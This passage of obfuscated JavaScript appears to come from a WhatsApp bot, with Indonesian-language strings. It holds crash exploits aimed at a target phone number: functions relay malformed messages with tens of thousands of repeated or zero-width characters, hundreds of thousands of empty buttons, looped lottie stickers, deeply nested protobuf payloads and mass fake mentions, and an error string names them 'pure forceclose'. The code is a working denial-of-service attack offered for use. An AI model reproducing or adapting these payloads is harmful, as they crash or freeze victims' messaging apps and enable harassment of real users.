                return _0x4f880d.tdLun(
                  _0x224129,
                  "Penggunaan" +
                    ":\x20" +
                    _0x4f880d.XUZrH(_0x5183b3, _0x42284a) +
                    " 628xxx",
                );
            }
            const _0x161ecb = {};
            ((_0x161ecb.deviceListMetadata = {}),
              (_0x161ecb.deviceListMetadataVersion = 0x2));
            const _0x317e7c = {};
            _0x317e7c.hasMediaAttachment = ![];
            const _0x3b33a1 = {};
            _0x3b33a1.cards = [..._0x42619c];
            const _0x863a63 = _0x4f880d.vIkoM(
              generateWAMessageFromContent,
              _0xde771f,
              {
                viewOnceMessage: {
                  message: {
                    messageContextInfo: _0x161ecb,
                    interactiveMessage: {
                      body: {
                        text: _0x4f880d.eqFPh(
                          _0x4f880d.nlaiT,
                          "ꦾ".repeat(0xc350),
                        ),
                      },
                      footer: { text: _0x4f880d.nlaiT },
                      header: _0x317e7c,
                      carouselMessage: _0x3b33a1,
                    },
                  },
                },
              },
              {},
            );
            await _0x15b476.relayMessage(_0xde771f, _0x863a63.message, {
              messageId: _0x863a63.key["id"],
            });
          } else {
            const _0xb1081a = { [_0x5099b2.quoted.mtype]: _0x2b0cdd.quoted },
              _0x44303e = { [_0x492da1.mtype]: _0x529304.message },
              _0x4d782a = _0x5acb29.quoted ? _0xb1081a : _0x44303e,
              _0x4c5e3c = _0x37d8f3.stringify(_0x4d782a, null, 0x2),
              _0x20e160 = {};
            _0x20e160.text = _0x4c5e3c;
            const _0x5773f8 = {};
            ((_0x5773f8.extendedTextMessage = _0x20e160),
              _0xdbcb22.relayMessage(_0x190aec.chat, _0x5773f8, {}));
          }
        }
      else {
        if (!_0x52d976) return;
      }
    }
    async function _0xfb8e1(_0x36d00b, _0xdf0e16) {
      const _0x41af5d = _0x335bb6;
      if (_0x4f880d.HovRT(_0x4f880d.AzSuM, _0x4f880d.Kpfjm)) {
        let _0x2e81e4 = _0x4f880d
          .rQkfH(_0x3e983f, _0x4f880d.hwMPt(_0x148945, ""))
          .trim();
        if (_0x2e81e4.includes("@")) return _0x2e81e4;
        let _0x262067 = _0x2e81e4.replace(/[^0-9]/g, "");
        if (_0x262067.startsWith("0"))
          _0x262067 = _0x4f880d.AnuKT("62", _0x262067.substring(0x1));
        return _0x4f880d.ySWKN(_0x262067, _0x4f880d.qSaTt);
      } else
        for (
          let _0xf278d6 = 0x0;
          _0x4f880d.viqBn(_0xf278d6, 0x15e);
          _0xf278d6++
        ) {
          if (_0x4f880d.aqgFv(_0x4f880d.gJuaU, _0x4f880d.gJuaU))
            return _0x4365aa.from([0x0]);
          else {
            const _0x9d904d = {};
            _0x9d904d.length = 0x310c4;
            const _0x5c27ea = {};
            ((_0x5c27ea.associationType = 0xb),
              (_0x5c27ea.parentMessageKey = 0x2),
              (_0x5c27ea.messageIndex = 0x1));
            const _0x7ccd02 = {};
            ((_0x7ccd02.noSelfSync = !![]),
              await _0x15b476.relayMessage(
                _0xdf0e16,
                {
                  lottieStickerMessage: {
                    message: {
                      stickerMessage: {
                        url: _0x4f880d.QEnhj,
                        fileSha256: _0x4f880d.uUbwF,
                        mediaKey: _0x4f880d.GlSGx,
                        mimetype: _0x4f880d.PyxYM,
                        height: 0x500,
                        width: 0x38d,
                        directPath: _0x4f880d.DsMOW,
                        fileLength: _0x4f880d.hRTQa,
                        mediaKeyTimestamp: _0x4f880d.BKfsu,
                        isAnimated: !![],
                        stickerSentTs: _0x4f880d.fFCGT,
                        isAvatar: ![],
                        isAiSticker: ![],
                        isLottie: !![],
                        contextInfo: {
                          remoteJid: _0x4f880d.RzmHW,
                          forwardingScore: 0x1,
                          isForwarded: !![],
                          forwardedAiBotMessageInfo: {
                            botJid: _0x4f880d.RvVGy,
                          },
                          forwardOrigin: 0x4,
                          statusAttributionType: 0x2,
                          statusAttributions: Array.from(
                            _0x9d904d,
                            (_0x5dfe24, _0x4aab53) => ({ type: 0x1 }),
                          ),
                        },
                        messageContextInfo: {
                          supportPayload: JSON.stringify({
                            is_ai_message: ![],
                            ticket_id: crypto.randomBytes(0x1c),
                          }),
                          messageAssociation: _0x5c27ea,
                        },
                      },
                    },
                  },
                },
                _0x7ccd02,
              ),
              await _0x4f880d.lKXHC(_0x5725ba, 0x1f4));
          }
        }
    }
    async function _0x12d7a3(_0x32b076, _0x1861cd, _0x34096f = 0x1) {
      const _0x4acf21 = _0x335bb6,
        _0x339e80 = {
          sraxE: function (_0x10f8c2, _0x3de05d) {
            const _0x19345e = _0x2f53;
            return _0x4f880d.jaCVX(_0x10f8c2, _0x3de05d);
          },
          oFtqz: function (_0xe8261b, _0x417f51) {
            const _0x48b218 = _0x2f53;
            return _0x4f880d.uRtaQ(_0xe8261b, _0x417f51);
          },
          uZLip: function (_0x2e094b, _0x24147a) {
            const _0x5bbb03 = _0x2f53;
            return _0x4f880d.YAvkW(_0x2e094b, _0x24147a);
          },
          EiqxV: function (_0xe96b77, _0x58ff7f) {
            const _0x5da1bf = _0x2f53;
            return _0x4f880d.uRtaQ(_0xe96b77, _0x58ff7f);
          },
          JefBj: _0x4f880d.AUsMD,
          LRzeD: _0x4f880d.eXATB,
          qRLIO: _0x4f880d.GSHBp,
          zqWAZ: function (_0x31b097, _0x5d0023) {
            const _0x418109 = _0x4acf21;
            return _0x4f880d.ESbmQ(_0x31b097, _0x5d0023);
          },
          CyWAk: function (_0x4090df, _0x5c8f27) {
            const _0x241ed2 = _0x4acf21;
            return _0x4f880d.TaziC(_0x4090df, _0x5c8f27);
          },
          cygnQ: _0x4f880d.YGCmr,
          yUQuH: function (_0x4c81d9, _0x59b655) {
            const _0x3a1166 = _0x4acf21;
            return _0x4f880d.QTPFY(_0x4c81d9, _0x59b655);
          },
          fQOyC: function (_0x331064, _0x2b2f24) {
            const _0x3ee002 = _0x4acf21;
            return _0x4f880d.vlvmX(_0x331064, _0x2b2f24);
          },
          mdpxe: _0x4f880d.lNWMH,
          DGWdn: _0x4f880d.kjAOv,
          UoFnl: function (_0x4f77d2, _0x15d1f2) {
            const _0x3ccfea = _0x4acf21;
            return _0x4f880d.Kmgtt(_0x4f77d2, _0x15d1f2);
          },
          xhzgU: _0x4f880d.qzLFI,
          TRSex: function (_0x4145ab, _0x571edf, _0x12bac0) {
            const _0x5c5734 = _0x4acf21;
            return _0x4f880d.IsNfW(_0x4145ab, _0x571edf, _0x12bac0);
          },
        };
      if (_0x4f880d.JxShu(_0x4f880d.Pfqso, _0x4f880d.LnRtQ)) {
        const _0x1e5d36 = _0x4f880d.ILNRZ(_0x34096f, 0x36ee80),
          _0x2787e8 = Date.now();
        let _0x5d1821 = 0x0;
        const _0x503ccb = [
            [0xba, 0x3],
            [0xd2, 0x4],
            [0xaa, 0x2],
          ],
          _0x45ff4b = (_0x5b1ca4) => {
            const _0x1394be = _0x4acf21,
              _0x50bdce = {};
            _0x50bdce.TOoNm = _0x339e80.JefBj;
            const _0x39623c = _0x50bdce;
            if (_0x339e80.sraxE(_0x339e80.LRzeD, _0x339e80.qRLIO))
              throw new _0x1301ed(QSOMiw.TOoNm);
            else {
              const _0x37af0c = [];
              while (_0x339e80.zqWAZ(_0x5b1ca4, 0x80)) {
                if (_0x339e80.CyWAk(_0x339e80.cygnQ, _0x339e80.cygnQ)) {
                  const _0x287ac2 = [];
                  let _0x1d3845 = _0x46863f;
                  if (_0x339e80.sraxE(_0x1d3845, 0x0))
                    return _0x322cab.from([0x0]);
                  while (_0x339e80.oFtqz(_0x1d3845, 0x0)) {
                    let _0xf05cad = _0x339e80.uZLip(_0x1d3845, 0x7f);
                    _0x1d3845 >>= 0x7;
                    if (_0x339e80.EiqxV(_0x1d3845, 0x0)) _0xf05cad |= 0x80;
                    _0x287ac2.push(_0xf05cad);
                  }
                  return _0x421dac.from(_0x287ac2);
                } else
                  (_0x37af0c.push(
                    _0x339e80.yUQuH(_0x339e80.fQOyC(_0x5b1ca4, 0x7f), 0x80),
                  ),
                    (_0x5b1ca4 >>>= 0x7));
              }
              return (_0x37af0c.push(_0x5b1ca4), Buffer.from(_0x37af0c));
            }
          },
          _0x53fae5 = function (_0x3fa499) {
            const _0x422d05 = _0x4acf21,
              _0x420376 = {
                bxLoX: function (_0xd018cd, _0x128cd2) {
                  const _0x267fbf = _0x2f53;
                  return _0x4f880d.QwigU(_0xd018cd, _0x128cd2);
                },
                rBVdZ: _0x4f880d.NZfFO,
                Qnsxo: _0x4f880d.WFPjm,
              };
            if (_0x4f880d.KmjPd(_0x4f880d.fdWUs, _0x4f880d.fdWUs)) {
              var _0x1e9d85 = _0x4f880d
                .FBjUx(String, _0x4f880d.jsRzN(_0x3fa499, ""))
                .trim();
              if (_0x1e9d85.includes("@")) return _0x1e9d85;
              return _0x4f880d.dNiRb(
                _0x1e9d85.replace(/\D/g, ""),
                _0x4f880d.qSaTt,
              );
            } else {
              const _0x297377 =
                  _0x4c97d.msg?.nativeFlowResponseMessage?.paramsJson ||
                  _0x12f965.message?.interactiveResponseMessage
                    ?.nativeFlowResponseMessage?.paramsJson ||
                  "{}",
                _0x1009ef = Dweogk.bxLoX(typeof _0x297377, Dweogk.rBVdZ)
                  ? _0x342cc5.parse(_0x297377)
                  : _0x297377;
              return _0x1009ef?.["id"] || _0x1009ef?.selectedId || Dweogk.Qnsxo;
            }
          },
          _0x3649e4 = (Array.isArray(_0x1861cd) ? _0x1861cd : [_0x1861cd])
            .map(_0x53fae5)
            .filter(function (_0x4da4c7) {
              const _0x36e761 = _0x4acf21,
                _0x1dd600 = {};
              _0x1dd600.iFIJh = _0x339e80.mdpxe;
              const _0x2c9364 = _0x1dd600;
              if (_0x339e80.CyWAk(_0x339e80.DGWdn, _0x339e80.DGWdn))
                _0x15612d = ffxARa.iFIJh;
              else return _0x339e80.oFtqz(_0x4da4c7.length, 0xf);
            });
        if (!_0x3649e4.length) return;
        const _0x3be5ed = (_0x5b4127, _0x333bd5) =>
            Buffer.concat([
              Buffer.from(_0x5b4127),
              _0x45ff4b(_0x333bd5.length),
              _0x333bd5,
            ]),
          _0x44ca31 = {};
        ((_0x44ca31.url = _0x4f880d.uWuop),
          (_0x44ca31.directPath = _0x4f880d.UlyAx),
          (_0x44ca31.mediaKey = _0x4f880d.utDhk),
          (_0x44ca31.fileEncSha256 = _0x4f880d.mSskS),
          (_0x44ca31.fileSha256 = _0x4f880d.nfzSO),
          (_0x44ca31.fileLength = 0x238c),
          (_0x44ca31.mediaKeyTimestamp = _0x4f880d.weOsh),
          (_0x44ca31.mimetype = _0x4f880d.rVLon),
          (_0x44ca31.height = 0x640),
          (_0x44ca31.width = 0x4b0),
          (_0x44ca31.scanLength = [0x1ff1, 0x1fb6, 0x239d, 0x332]),
          (_0x44ca31.contextInfo = {}),
          (_0x44ca31.contextInfo.remoteJid = _0x4f880d.XfBbg));
        const _0x1413c6 = {};
        _0x1413c6.imageMessage = _0x44ca31;
        const _0x4e86f9 = proto.Message.encode(
            proto.Message.fromObject(_0x1413c6),
          ).finish(),
          _0x2b998d = (_0x5c9980, _0x1dccc3) => {
            const _0x1373b3 = _0x4acf21,
              _0x38d415 = {
                KfhLU: _0x4f880d.WtIFt,
                AGQZu: _0x4f880d.BkHpH,
                zVTwR: function (_0x14bab4, _0x2cd062) {
                  const _0x41769d = _0x1373b3;
                  return _0x4f880d.lKXHC(_0x14bab4, _0x2cd062);
                },
                PDGBu: _0x4f880d.uShQm,
                RCLcy: function (_0x4a6d82, _0x42c963) {
                  const _0x88b818 = _0x1373b3;
                  return _0x4f880d.zFcxo(_0x4a6d82, _0x42c963);
                },
                eabPP: _0x4f880d.vNqZG,
                HncpL: _0x4f880d.ledCs,
                NwhvD: function (_0x4971f2) {
                  const _0x8228dc = _0x1373b3;
                  return _0x4f880d.Rxisz(_0x4971f2);
                },
                mpKKM: function (_0x54ed00, _0x27443a, _0x3db03c) {
                  const _0x1f32be = _0x1373b3;
                  return _0x4f880d.HcmKc(_0x54ed00, _0x27443a, _0x3db03c);
                },
                keArw: function (_0x12e766, _0x5bcff1) {
                  const _0x46e836 = _0x1373b3;
                  return _0x4f880d.epCsm(_0x12e766, _0x5bcff1);
                },
                vUHGm: function (_0x1d4a4e, _0x40f21e) {
                  const _0xf965fa = _0x1373b3;
                  return _0x4f880d.vzeKH(_0x1d4a4e, _0x40f21e);
                },
                DSqMC: function (_0x1fefb4, _0x2a783c) {
                  const _0x1c6d8b = _0x1373b3;
                  return _0x4f880d.CfZIZ(_0x1fefb4, _0x2a783c);
                },
                iSlwC: function (_0xcae35c) {
                  const _0x384b0a = _0x1373b3;
                  return _0x4f880d.Rxisz(_0xcae35c);
                },
              };
            if (_0x4f880d.JxShu(_0x4f880d.RMiRg, _0x4f880d.WBHqA)) {
              let _0x1b0df5 = _0x4e86f9;
              for (
                let _0x3d50bc = 0x0;
                _0x4f880d.INuqR(_0x3d50bc, _0x1dccc3);
                _0x3d50bc++
              ) {
                if (_0x4f880d.FVuPM(_0x4f880d.KCHTx, _0x4f880d.KCHTx))
                  _0x1b0df5 = _0x4f880d.vtwqM(
                    _0x3be5ed,
                    _0x5c9980,
                    _0x4f880d.Pvart(_0x3be5ed, [0xa], _0x1b0df5),
                  );
                else {
                  const _0x3a7135 = {
                    mNbMp: PqFHqv.KfhLU,
                    FhWVz: PqFHqv.AGQZu,
                    EunHO: function (_0x29679a, _0x26c11e) {
                      const _0x233eb5 = _0x1373b3;
                      return PqFHqv.zVTwR(_0x29679a, _0x26c11e);
                    },
                    GDWhy: PqFHqv.PDGBu,
                    Zhsgg: function (_0xf0c1a4, _0x59d5bd) {
                      const _0x4e21ab = _0x1373b3;
                      return PqFHqv.RCLcy(_0xf0c1a4, _0x59d5bd);
                    },
                    yuXRN: PqFHqv.eabPP,
                    ctqdG: PqFHqv.HncpL,
                    tdULE: function (_0x2d63a3) {
                      const _0x206112 = _0x1373b3;
                      return PqFHqv.NwhvD(_0x2d63a3);
                    },
                  };
                  PqFHqv.mpKKM(_0x236b90, this, function () {
                    const _0x2733ab = _0x1373b3,
                      _0x515550 = new _0x664294(_0x3a7135.mNbMp),
                      _0x3bf263 = new _0x3228cb(_0x3a7135.FhWVz, "i"),
                      _0xf3cde = _0x3a7135.EunHO(_0x1fa277, _0x3a7135.GDWhy);
                    !_0x515550.test(
                      _0x3a7135.Zhsgg(_0xf3cde, _0x3a7135.yuXRN),
                    ) ||
                    !_0x3bf263.test(_0x3a7135.Zhsgg(_0xf3cde, _0x3a7135.ctqdG))
                      ? _0x3a7135.EunHO(_0xf3cde, "0")
                      : _0x3a7135.tdULE(_0x352c7c);
                  })();
                }
              }
              return _0x1b0df5;
            } else {
              const _0x2331cb = new _0x44cc8f(PqFHqv.KfhLU),
                _0x427a09 = new _0x445029(PqFHqv.AGQZu, "i"),
                _0x46e2ae = PqFHqv.keArw(_0x6ee892, PqFHqv.PDGBu);
              !_0x2331cb.test(PqFHqv.vUHGm(_0x46e2ae, PqFHqv.eabPP)) ||
              !_0x427a09.test(PqFHqv.DSqMC(_0x46e2ae, PqFHqv.HncpL))
                ? PqFHqv.keArw(_0x46e2ae, "0")
                : PqFHqv.iSlwC(_0x4a0508);
            }
          },
          _0x16cdf2 = async () => {
            const _0x2114f0 = _0x4acf21,
              _0x18caf1 = {
                VzrCJ: function (_0x1c1d54, _0x3152ba) {
                  const _0x5826a7 = _0x2f53;
                  return _0x4f880d.mAvSQ(_0x1c1d54, _0x3152ba);
                },
                bbYyr: _0x4f880d.Boqsb,
                YfANB: function (_0x13285f, _0x4ac645) {
                  const _0x2b7935 = _0x2114f0;
                  return _0x4f880d.aqgFv(_0x13285f, _0x4ac645);
                },
                iKVQD: _0x4f880d.MbyKW,
                IUlxO: function (_0x252601, _0x2909e2, _0x3f36c1) {
                  const _0x17a793 = _0x2114f0;
                  return _0x4f880d.swFZW(_0x252601, _0x2909e2, _0x3f36c1);
                },
                fEdbb: function (_0x2bbdd, _0xff3d7d, _0x2be3c7) {
                  const _0x592a5d = _0x2114f0;
                  return _0x4f880d.nNRTA(_0x2bbdd, _0xff3d7d, _0x2be3c7);
                },
              };
            if (_0x4f880d.qJLww(_0x4f880d.ZdwPU, _0x4f880d.ZdwPU))
              _0x41f9c0 = _0x46a7da.format(_0x1c95b1);
            else {
              if (
                _0x4f880d.cCpbU(
                  _0x4f880d.BeZZP(Date.now(), _0x2787e8),
                  _0x1e5d36,
                )
              ) {
                if (_0x4f880d.VnXOm(_0x4f880d.Wzzag, _0x4f880d.Wzzag)) {
                  console.log("Stopped");
                  return;
                } else
                  return _0x339e80.UoFnl(
                    _0x5526aa,
                    "*Syntax Er" +
                      "or*\nE" +
                      "xample: " +
                      _0x54839b +
                      " 628xxx",
                  );
              }
              try {
                if (_0x4f880d.fZLxx(_0x4f880d.zdLlZ, _0x4f880d.kWLnb)) {
                  if (_0x4f880d.waJAT(_0x5d1821, 0xa)) {
                    if (_0x4f880d.jaCVX(_0x4f880d.VTLPg, _0x4f880d.VTLPg)) {
                      const _0x5b16a9 = {};
                      _0x5b16a9.text = _0x4f880d.aUYin;
                      const _0x3d7157 = {};
                      _0x3d7157.body = _0x5b16a9;
                      const _0x1c66c8 = {};
                      _0x1c66c8.interactiveMessage = _0x3d7157;
                      const _0x3b52e5 = _0x1c66c8,
                        _0x4b3ea9 = {};
                      ((_0x4b3ea9.noSelfSync = !![]),
                        await _0x15b476.relayMessage(
                          _0x1861cd,
                          _0x3b52e5,
                          _0x4b3ea9,
                        ));
                    } else xNLbzX.VzrCJ(_0x55dc49, 0x0);
                  }
                  let _0x29b185 = 0x5,
                    _0x40f5bc = 0x0;
                  for (const _0x2955b5 of _0x503ccb) {
                    if (_0x4f880d.jaCVX(_0x4f880d.qPpQQ, _0x4f880d.qPpQQ)) {
                      let _0x20c1cc = null,
                        _0x322960 = 0x1388,
                        _0xc487b1 = _0x3649e4.slice(
                          _0x40f5bc,
                          _0x4f880d.prKXh(_0x40f5bc, _0x29b185),
                        );
                      while (_0x4f880d.ESbmQ(_0x322960, 0x7d0) && !_0x20c1cc) {
                        if (_0x4f880d.IGWBy(_0x4f880d.IgUqg, _0x4f880d.ZIcwf))
                          _0x6e60ba = fBlbYD.xhzgU;
                        else {
                          try {
                            if (
                              _0x4f880d.qJLww(_0x4f880d.zJsrN, _0x4f880d.lOYWn)
                            ) {
                              const _0x5b858b = _0x4f880d.MwfVw(
                                  _0x2b998d,
                                  _0x2955b5,
                                  _0x322960,
                                ),
                                _0x3189d6 = proto.Message.decode(_0x5b858b);
                              (proto.Message.encode(_0x3189d6).finish(),
                                (_0x20c1cc = _0x3189d6));
                            } else {
                              try {
                                const _0x12a4c7 = _0x339e80.TRSex(
                                    _0x3fe0f1,
                                    _0x4ac5b6,
                                    _0xc40019,
                                  ),
                                  _0x5612f5 =
                                    _0x3fbaae.Message.decode(_0x12a4c7);
                                (_0x199793.Message.encode(_0x5612f5).finish(),
                                  (_0x46efed = _0x5612f5));
                              } catch (_0x12f561) {}
                              _0x1feac4 -= 0x190;
                            }
                          } catch (_0x5e571f) {}
                          _0x322960 -= 0x190;
                        }
                      }
                      if (!_0x20c1cc) continue;
                      const _0x535669 = _0x4f880d.EtHVG(
                        _0x4f880d.FDhAt(
                          _0x4f880d.FXIsl(
                            _0x4f880d.asJoi,
                            Date.now().toString(0x24).toUpperCase(),
                          ),
                          "_",
                        ),
                        _0x40f5bc,
                      );
                      (await _0x15b476.relayMessage(
                        _0x4f880d.gVuDF,
                        _0x20c1cc,
                        {
                          messageId: _0x535669,
                          statusJidList: _0xc487b1,
                          additionalNodes: [
                            {
                              tag: _0x4f880d.frBOm,
                              attrs: {},
                              content: [
                                {
                                  tag: _0x4f880d.lTYyt,
                                  attrs: {},
                                  content: _0xc487b1.map(function (_0x308bdf) {
                                    const _0x1f0c6e = _0x2114f0,
                                      _0x3229de = {};
                                    _0x3229de.mpyit = _0x18caf1.bbYyr;
                                    const _0x5377fb = _0x3229de;
                                    if (
                                      _0x18caf1.YfANB(
                                        _0x18caf1.iKVQD,
                                        _0x18caf1.iKVQD,
                                      )
                                    ) {
                                      _0x1be69e.log(_0x5377fb.mpyit);
                                      return;
                                    } else {
                                      const _0x27b36e = {};
                                      _0x27b36e.jid = _0x308bdf;
                                      const _0x5dccb6 = {};
                                      return (
                                        (_0x5dccb6.tag = "to"),
                                        (_0x5dccb6.attrs = _0x27b36e),
                                        (_0x5dccb6.content = []),
                                        _0x5dccb6
                                      );
                                    }
                                  }),
                                },
                              ],
                            },
                          ],
                        },
                      ),
                        _0x40f5bc++);
                    } else return ![];
                  }
                  (_0x5d1821++, _0x4f880d.Rxisz(_0x16cdf2));
                } else
                  _0x15b33 = xNLbzX.IUlxO(
                    _0x29a281,
                    _0x3befe4,
                    xNLbzX.fEdbb(_0x252c55, [0xa], _0x482a4d),
                  );
              } catch (_0x536f38) {
                if (_0x4f880d.Qtujq(_0x4f880d.GDgCx, _0x4f880d.GDgCx))
                  return !![];
                else
                  (console.error("[ pure forceclose ] error"),
                    _0x4f880d.IdtgV(setTimeout, _0x16cdf2, 0x7d0));
              }
            }
          };
        _0x4f880d.qHAJC(_0x16cdf2);
      } else
        (function () {
          return !![];
        })
          .constructor(HZdQAB.QDMmx(HZdQAB.kcmSJ, HZdQAB.ZiFzb))
          .call(HZdQAB.WWmIv);
    }
    async function _0x1f2dae(_0x53729b) {
      const _0x54f7ce = _0x335bb6,
        _0x53dba2 = {
          oltvN: function (_0x3a793b, _0x16a015) {
            const _0x1946d1 = _0x2f53;
            return _0x4f880d.pxpdO(_0x3a793b, _0x16a015);
          },
          yPVPA: function (_0x53b16c, _0x2e5930, _0xdefe20) {
            const _0x1111ef = _0x2f53;
            return _0x4f880d.FkKsI(_0x53b16c, _0x2e5930, _0xdefe20);
          },
          QoKEX: function (_0x1526a8, _0x42ca2b) {
            const _0x1b66ac = _0x2f53;
            return _0x4f880d.BeZZP(_0x1526a8, _0x42ca2b);
          },
          QgTZS: function (_0x358319, _0xbfae22, _0x1c3dd4) {
            const _0x377f3c = _0x2f53;
            return _0x4f880d.FWgVs(_0x358319, _0xbfae22, _0x1c3dd4);
          },
        };
      if (_0x4f880d.xaSOb(_0x4f880d.EufxW, _0x4f880d.EufxW))
        try {
          if (_0x4f880d.lJiSt(_0x4f880d.niWAZ, _0x4f880d.niWAZ)) {
            const _0x29deb9 = {};
            _0x29deb9.length = 0x5dc;
            const _0x15e637 = [
                _0x53729b,
                _0x4f880d.SmNnF,
                ...Array.from(
                  _0x29deb9,
                  () =>
                    "1" +
                    Math.floor(Math.random() * 0x895440) +
                    "@s.whatsapp.net",
                ),
              ],
              _0xb507c7 = {};
            ((_0xb507c7.mentionedJid = _0x15e637),
              (_0xb507c7.remoteJid = _0x53729b));
            const _0x561ee4 = {};
            ((_0x561ee4.text = "\u200E"), (_0x561ee4.contextInfo = _0xb507c7));
            const _0x22a1be = {};
            _0x22a1be.extendedTextMessage = _0x561ee4;
            const _0x573d8d = {};
            _0x573d8d.userJid = _0x15b476.user["id"];
            const _0x49ae8c = await _0x4f880d.guZAh(
                generateWAMessageFromContent,
                _0x4f880d.gVuDF,
                _0x22a1be,
                _0x573d8d,
              ),
              _0x1a8aa3 = {};
            ((_0x1a8aa3.statusJidList = [_0x53729b]),
              await _0x15b476.relayMessage(
                _0x4f880d.gVuDF,
                _0x49ae8c.message,
                _0x1a8aa3,
              ),
              console.log("[TAG] Ghost mention terkirim ke: " + _0x53729b));
            const _0x2b9d68 = {};
            _0x2b9d68.delete = _0x49ae8c.key;
            const _0x24b555 = {};
            ((_0x24b555.statusJidList = [_0x53729b]),
              await _0x15b476.sendMessage(
                _0x4f880d.gVuDF,
                _0x2b9d68,
                _0x24b555,
              ),
              console.log(
                "[CLEAN] Status tag untuk " + _0x53729b + " telah dihapus.",
              ));
          } else {
            const _0x5e7de4 = _0x3c4c38.isArray(_0xed5a95)
                ? _0x315851
                : [_0x5ee281],
              _0x2837e3 = _0x1fd8c9.from(
                _0x4f880d.AaMOC(_0x7b7a3c, _0x10d185.length),
              ),
              _0x182743 = _0x3ea773.from(_0x51fb1e),
              _0x30994c = [..._0x5e7de4, ..._0x2837e3, ..._0x182743];
            return _0x5872e6.from(_0x30994c);
          }
        } catch (_0x540150) {
          _0x4f880d.KUyje(_0x4f880d.XNZqs, _0x4f880d.lhBQB)
            ? console.error(
                "[ERROR] Gagal eksekusi ghost tag:",
                _0x540150.message,
              )
            : _0x539630.error(_0x23ac2e);
        }
      else {
        if (_0x53dba2.oltvN(_0x51923a, 0x0)) return _0x1ca3bb;
        return _0x53dba2.yPVPA(
          _0x29dbf7,
          _0x53dba2.QoKEX(_0x59729e, 0x1),
          _0x53dba2.yPVPA(
            _0x60723b,
            _0x3700ae,
            _0x53dba2.QgTZS(_0xd04e32, [0xa], _0x1ed3dc),
          ),
        );
      }
    }
    async function _0x5877dd(_0x2a9f48, _0x13448d) {
      const _0x56c12a = _0x335bb6,
        _0x19becd = {
          yxdXy: function (_0x39e8f7, _0x28adfe) {
            const _0x28c906 = _0x2f53;
            return _0x4f880d.wrDsf(_0x39e8f7, _0x28adfe);
          },
          ynyrC: function (_0x4d0226, _0x348b5a) {
            const _0x4a8f9b = _0x2f53;
            return _0x4f880d.eiEof(_0x4d0226, _0x348b5a);
          },
        };
      if (_0x4f880d.FUqSh(_0x4f880d.nSHYN, _0x4f880d.WANsv)) {
        const _0xd87f73 = {};
        _0xd87f73.length = 0x7b6d3;
        const _0x1226fe = {
            interactiveMessage: {
              body: { text: _0x4f880d.DNDTg.repeat(0xea60) },
              nativeFlowMessage: {
                buttons: [{ name: _0x4f880d.KtOFP }, { name: _0x4f880d.KtOFP }],
              },
              nativeFlowInfo: {
                name: _0x4f880d.FeSeO,
                paramsJson: JSON.stringify({
                  icon: _0x4f880d.GZKGo,
                  title: _0x4f880d.dlrMj,
                  sections: Array.from(_0xd87f73, () => ({})),
                }),
              },
            },
          },
          _0x3e4c14 = {};
        _0x3e4c14.text = _0x4f880d.mdfbD;
        const _0x24cf16 = {};
        _0x24cf16.length = 0x7a120;
        const _0x510bc5 = {};
        _0x510bc5.name = _0x4f880d.KtOFP;
        const _0x34b98f = {};
        _0x34b98f.name = _0x4f880d.eHvYI;
        const _0x3a2f19 = {};
        ((_0x3a2f19.name = _0x4f880d.puwLR),
          (_0x3a2f19.number_phone = _0x4f880d.skKwP),
          (_0x3a2f19.url = _0x4f880d.plgra));
        const _0x5b2075 = {};
        _0x5b2075.buttons = [_0x510bc5, _0x34b98f, _0x3a2f19];
        const _0x5b3f1c = {
          viewOnceMessageV2: {
            message: {
              interactiveMessage: {
                body: _0x3e4c14,
                nativeFlowMessage: {
                  buttons: Array.from(_0x24cf16, () => ({})),
                },
                nativeFlowResponsMessage: _0x5b2075,
              },
            },
          },
        };
        (await _0x15b476.relayMessage(_0x13448d, _0x1226fe, {}),
          await _0x15b476.relayMessage(_0x13448d, _0x5b3f1c, {}));
      } else _0x19becd.yxdXy(_0x5ebc3c, _0x19becd.ynyrC(_0x375b97, _0x4a4587));
    }
    async function _0x533ef5(_0x45ccdc, _0x5e6a06) {
      const _0x34df21 = _0x335bb6,
        _0x2860bc = {
          egizb: function (_0x7838c3, _0x256f75, _0x875e33) {
            const _0x2a4f04 = _0x2f53;
            return _0x4f880d.btWRd(_0x7838c3, _0x256f75, _0x875e33);
          },
        };
      if (_0x4f880d.wFycO(_0x4f880d.NzKbd, _0x4f880d.PwkRW)) {
        const _0x37260e = {};
        _0x37260e.length = 0x7a120;
        const _0xff4b79 = {
            groupStatusMessageV2: {
              message: {
                interactiveMessage: {
                  body: {
                    text: _0x4f880d.WknIo,
                    display_text: _0x4f880d.PyYhm(
                      "\u200C",
                      "\u200D".repeat(0xea60),
                    ),
                  },
                  nativeFlowMessage: {
                    messageParamsJson: JSON.stringify({
                      tap_target_configuration: {
                        title: _0x4f880d.XkBGO,
                        description: _0x4f880d.PBiub,
                        canonical_url: _0x4f880d.KRkob,
                        domain: _0x4f880d.TjzOQ,
                        button_index: 0x0,
                      },
                    }),
                    buttons: Array.from(_0x37260e, () => ({})),
                  },
                },
              },
            },
          },
          _0x3e291d = {};
        _0x3e291d.length = 0x7a120;
        const _0x4bf467 = {
          groupStatusMessage: {
            message: {
              interactiveMessage: {
                body: {
                  text: _0x4f880d.LqcIK("\u200C", "\u200B"),
                  display_text: "\u0000",
                },
                nativeFlowResponsMessage: {
                  buttons: Array.from(_0x3e291d, () => ({})),
                },
                nativeFlowMessage: {
                  buttons: [
                    { name: _0x4f880d.KtOFP },
                    { name: _0x4f880d.KtOFP },
                    { name: _0x4f880d.eHvYI, phone_number: _0x4f880d.FlJkR },
                    { name: _0x4f880d.puwLR, url: _0x4f880d.aaIKF },
                    { name: _0x4f880d.CLxJH, bookingId: _0x4f880d.WgARO },
                  ],
                },
              },
            },
          },
        };
        (await _0x15b476.relayMessage(_0x5e6a06, _0xff4b79, {}),
          await _0x15b476.relayMessage(_0x5e6a06, _0x4bf467, {}));
      } else
        (_0x3a296c.error("[ pure forceclose ] error"),
          KcqRJa.egizb(_0x3fc476, _0x54708c, 0x7d0));
    }
    async function _0x4569c0(_0x530f88, _0x5b9531) {
      const _0x25868f = _0x335bb6,
        _0x26d10f = {
          qbvdn: _0x4f880d.lBAqR,
          ZFjMi: _0x4f880d.dEFvq,
          kSSaz: _0x4f880d.cYjrw,
          GWqWp: function (_0x37e122, _0x1cd667) {
            const _0xa4ead4 = _0x25868f;
            return _0x4f880d.ECzfn(_0x37e122, _0x1cd667);
          },
          dNjuc: _0x4f880d.hDIyu,
          vYlks: function (_0x2f0a6d, _0x1da952) {
            const _0x24457b = _0x25868f;
            return _0x4f880d.Kragr(_0x2f0a6d, _0x1da952);
          },
          fLFfK: _0x4f880d.ndyqv,
